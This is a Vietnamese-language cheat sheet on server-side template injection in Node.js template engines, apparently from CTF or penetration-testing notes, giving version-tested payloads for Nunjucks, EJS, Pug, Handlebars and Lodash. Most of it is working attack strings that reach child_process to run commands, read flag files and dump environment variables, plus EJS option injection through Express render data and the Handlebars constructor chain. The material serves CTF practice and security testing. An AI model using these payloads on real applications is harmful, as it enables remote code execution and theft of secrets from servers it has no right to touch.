# SSTI trong JavaScript (Node.js)

Các engine của Node.js hầu như không có sandbox: biểu thức trong template là mã JavaScript thật. Mấu chốt của mọi payload là **lấy được module `child_process` hoặc `fs`** từ bên trong template.

> **Đã chạy thử** trên Node.js 22 với Nunjucks 3.2, EJS 3.1 và 7.0, Pug 3.0, Handlebars 4.0 và 4.7, Lodash 4.18.

## Mục lục

- [Lấy module từ bên trong template](#lấy-module-từ-bên-trong-template)
- [Nunjucks](#nunjucks)
- [EJS](#ejs)
- [Pug](#pug)
- [Handlebars](#handlebars)
- [Lodash template](#lodash-template)

## Lấy module từ bên trong template

Trong template thường không có sẵn `require`. Có hai cách lấy module, thử lần lượt:

| Cách | Khi nào dùng được |
|---|---|
| `global.process.mainModule.require('child_process')` | Ứng dụng viết kiểu CommonJS (dùng `require`), phổ biến nhất |
| `process.getBuiltinModule('child_process')` | Node.js từ bản 22.3 và 20.16, chạy được cả với ứng dụng ES module (dùng `import`) |

Với ứng dụng ES module, `process.mainModule` là `undefined`, nên payload dùng `mainModule` sẽ lỗi. Khi đó chuyển sang `getBuiltinModule`.

Chạy lệnh và đọc tệp:

```js
process.mainModule.require('child_process').execSync('id').toString()
process.getBuiltinModule('fs').readFileSync('/flag', 'utf8')
```

## Nunjucks

Nunjucks có cú pháp giống hệt Jinja2, nhưng chạy JavaScript. Nhận diện: `{{7*7}}` và `{{7*'7'}}` đều ra `49`.

```text
{{range.constructor("return process.mainModule.require('child_process').execSync('id')")()}}
{{range.constructor("return process.getBuiltinModule('fs').readFileSync('/flag','utf8')")()}}
{{range.constructor("return JSON.stringify(process.env)")()}}
```

Vì sao chạy được? `range` là một hàm có sẵn trong Nunjucks. Mọi hàm JavaScript đều có thuộc tính `constructor` trỏ tới `Function`, và `Function("mã")` tạo ra một hàm mới từ chuỗi mã bất kỳ. Gọi hàm đó là chạy mã của bạn.

`range` bị chặn thì dùng hàm khác cũng có sẵn: `cycler.constructor(...)`, `joiner.constructor(...)` (đều đã thử).

## EJS

EJS nhúng JavaScript thẳng vào HTML. Nhận diện: `<%= 7*7 %>` ra `49`.

```text
<%= process.mainModule.require('child_process').execSync('id') %>
<%= process.getBuiltinModule('fs').readFileSync('/flag') %>
<%- include('/flag.txt') %>
```

`include` tự thêm đuôi `.ejs` khi tên tệp không có đuôi, nên `include('/flag')` sẽ tìm `/flag.ejs` và lỗi. Tệp có đuôi như `/flag.txt` thì đọc được.

**Chèn tuỳ chọn của EJS qua dữ liệu render.** Đây là lỗi rất hay gặp trong CTF: ứng dụng Express viết `res.render('trang', req.query)` hoặc `res.render('trang', req.body)`. Express đọc khoá `settings['view options']` trong dữ liệu này và truyền thẳng vào EJS như **tuỳ chọn biên dịch**. Một số tuỳ chọn được chèn nguyên văn vào mã JavaScript mà EJS sinh ra:

```text
?settings[view options][client]=1&settings[view options][escapeFunction]=1;return process.mainModule.require('child_process').execSync('id').toString()
?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('LỆNH');s
```

Dòng đầu trả kết quả lệnh ngay trong trang. Dòng thứ hai chỉ chạy lệnh mà không in kết quả, nên hãy chọn lệnh gửi dữ liệu ra ngoài hoặc ghi vào thư mục tĩnh của web.

Kết quả kiểm thử:

| Phiên bản EJS | `outputFunctionName` | `client` + `escapeFunction` |
|---|---|---|
| 3.1.6 | Chạy | Chạy |
| 3.1.9, 3.1.10 | Bị chặn | Chạy |
| 7.0.2 | Bị chặn | Bị chặn |

Cú pháp `settings[view options][...]` trong URL chỉ tạo được đối tượng lồng nhau khi server dùng bộ đọc hiểu ngoặc vuông (Express 4). Với Express 5, gửi bằng body JSON: `{"settings": {"view options": {"client": true, "escapeFunction": "..."}}}`. Hai tuỳ chọn này cũng là "đích đến" quen thuộc của [Prototype Pollution](../Prototype-Pollution/README.md).

## Pug

Nhận diện: `#{7*7}` ra `49` (Pug viết thẻ HTML không có dấu `<>`, ví dụ `p Xin chào`).

```text
#{process.mainModule.require('child_process').execSync('id')}
#{process.getBuiltinModule('fs').readFileSync('/flag','utf8')}
```

Pug còn có dòng mã bắt đầu bằng dấu gạch ngang, dùng khi bạn chèn được cả xuống dòng:

```text
- var x = process.mainModule.require('child_process').execSync('id')
p= x
```

## Handlebars

Handlebars được thiết kế "không có logic": không tính toán, không gọi hàm tuỳ ý. Nhận diện: `{{7*7}}` gây lỗi `Parse error on line 1`, còn `{{this}}` in ra `[object Object]`.

**Đọc dữ liệu được truyền vào template** (chạy trên mọi phiên bản):

```text
{{#each this}}{{@key}}={{this}} {{/each}}
```

Dòng này in ra mọi biến của template, rất hay chứa flag hoặc khoá bí mật.

**Chạy lệnh trên bản cũ.** Payload kinh điển dưới đây lợi dụng `constructor` của chuỗi để tạo hàm mới. Đã thử: **chạy trên Handlebars 4.0.13**, không chạy trên 4.1.2, 4.3.0 và 4.7.10 (các bản mới chặn truy cập `constructor` và các thuộc tính không phải của riêng đối tượng).

```text
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.mainModule.require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

Ý tưởng: dựng hai mảng, một mảng chứa hàm `Function` (lấy từ `constructor` của `string.sub`), mảng kia chứa đoạn mã cần chạy, rồi dùng `apply` để gọi `Function(đoạn_mã)`. Khi gửi trong URL, nhớ mã hoá toàn bộ payload.

## Lodash template

Hàm `_.template()` của Lodash nhận cả hai cú pháp. Nhận diện: `<%= 7*7 %>` và `${7*7}` đều ra `49`.

```text
<%= process.mainModule.require('child_process').execSync('id') %>
${process.getBuiltinModule('fs').readFileSync('/flag','utf8')}
```

Cú pháp `${...}` rất đáng chú ý: lập trình viên tưởng chỉ có `<% %>` mới nguy hiểm nên lọc dấu `<`, nhưng `${}` vẫn chạy.
